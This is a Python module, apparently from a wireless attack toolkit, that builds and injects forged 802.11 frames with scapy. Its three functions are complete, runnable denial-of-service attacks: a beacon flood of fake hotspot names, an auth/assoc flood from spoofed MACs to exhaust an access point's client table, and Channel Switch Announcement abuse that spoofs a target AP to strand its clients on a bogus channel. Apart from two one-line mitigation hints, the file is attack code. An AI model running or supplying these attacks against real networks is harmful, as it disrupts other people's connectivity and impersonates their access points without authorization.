"""scapy-based 802.11 frame modules: beacon flood, auth/assoc flood, CSA abuse.

Used when mdk4 is absent (scapy 2.x is a lighter dependency). All of these
transmit forged 802.11 frames and therefore need the adapter in monitor mode
with working injection. They are bounded by a time limit / Ctrl-C.
"""
import time
import random

from . import ui

try:
    from scapy.all import (RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11Auth,
                           Dot11AssoReq, sendp, conf as _scapy_conf)
    HAVE_SCAPY = True
except Exception:
    HAVE_SCAPY = False


def _rand_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(
        random.randint(0, 255) for _ in range(5))


def _need_scapy(mod):
    if not HAVE_SCAPY:
        ui.bad(f"python-scapy not available — {mod} unavailable "
               "(pip install scapy, or install mdk4)")
        return False
    return True


def beacon_flood(mon, duration=0):
    if not _need_scapy("beacon flood"):
        return {"type": "beacon", "captured": False}
    names = ["Free WiFi", "xfinitywifi", "Guest", "Airport_Free", "Starbucks",
             "CoffeeShop", "Hotel-Guest", "Public_WiFi", "linksys", "NETGEAR"]
    ui.action("beacon flood via scapy (Ctrl-C to stop)")
    sent = 0
    try:
        with ui.Spinner("flooding fake beacons") as sp:
            end = time.time() + duration if duration else None
            while end is None or time.time() < end:
                ssid = random.choice(names) + "_%02d" % random.randint(0, 99)
                mac = _rand_mac()
                frame = (RadioTap() /
                         Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                               addr2=mac, addr3=mac) /
                         Dot11Beacon(cap="ESS") /
                         Dot11Elt(ID="SSID", info=ssid) /
                         Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x24\x30\x48\x6c"))
                sendp(frame, iface=mon, count=8, inter=0.002, verbose=0)
                sent += 8
                sp.set_label(f"beacon flood — {sent} frames, last SSID '{ssid}'")
    except KeyboardInterrupt:
        ui.warn("beacon flood stopped by user")
    return {"type": "beacon", "captured": False, "frames": sent}


def assoc_flood(mon, target, duration=60):
    """Auth/assoc request flood to exhaust an AP's client table."""
    if not _need_scapy("assoc flood"):
        return {"type": "assocflood", "captured": False}
    bssid = target.bssid
    ui.action(f"auth/assoc flood against {ui.paint(bssid, ui.C.cyan)} "
              f"(~{duration}s, Ctrl-C to stop)")
    sent = 0
    try:
        with ui.Spinner("flooding auth/assoc requests from random MACs") as sp:
            end = time.time() + duration
            while time.time() < end:
                mac = _rand_mac()
                auth = (RadioTap() /
                        Dot11(type=0, subtype=11, addr1=bssid, addr2=mac, addr3=bssid) /
                        Dot11Auth(algo=0, seqnum=1, status=0))
                asso = (RadioTap() /
                        Dot11(type=0, subtype=0, addr1=bssid, addr2=mac, addr3=bssid) /
                        Dot11AssoReq(cap="ESS", listen_interval=10) /
                        Dot11Elt(ID="SSID", info=(target.essid or "")) /
                        Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96"))
                sendp(auth, iface=mon, count=4, inter=0.001, verbose=0)
                sendp(asso, iface=mon, count=4, inter=0.001, verbose=0)
                sent += 8
                sp.set_label(f"assoc flood — {sent} frames from spoofed MACs")
    except KeyboardInterrupt:
        ui.warn("assoc flood stopped by user")
    ui.info("mitigation: client-table limits / rate limiting on the AP")
    return {"type": "assocflood", "captured": False, "frames": sent}


def csa_attack(mon, target, duration=30):
    """Channel Switch Announcement abuse: tell clients to move to a bogus channel."""
    if not _need_scapy("CSA abuse"):
        return {"type": "csa", "captured": False}
    bssid = target.bssid
    bogus = 177  # non-existent/invalid for most clients
    ui.action(f"CSA abuse on {ui.paint(bssid, ui.C.cyan)} → bogus channel {bogus}")
    # CSA element: ID=37, [switch-mode, new-channel, switch-count]
    csa = Dot11Elt(ID=37, info=bytes([1, bogus, 1]))
    frame = (RadioTap() /
             Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                   addr2=bssid, addr3=bssid) /
             Dot11Beacon(cap="ESS") /
             Dot11Elt(ID="SSID", info=(target.essid or "")) / csa)
    sent = 0
    try:
        with ui.Spinner("sending beacons with Channel-Switch-Announcement") as sp:
            end = time.time() + duration
            while time.time() < end:
                sendp(frame, iface=mon, count=16, inter=0.01, verbose=0)
                sent += 16
                sp.set_label(f"CSA frames sent: {sent}")
    except KeyboardInterrupt:
        ui.warn("CSA abuse stopped by user")
    ui.info("mitigation: 802.11w (PMF) protects the beacon/action CSA path on WPA3")
    return {"type": "csa", "captured": False, "frames": sent}
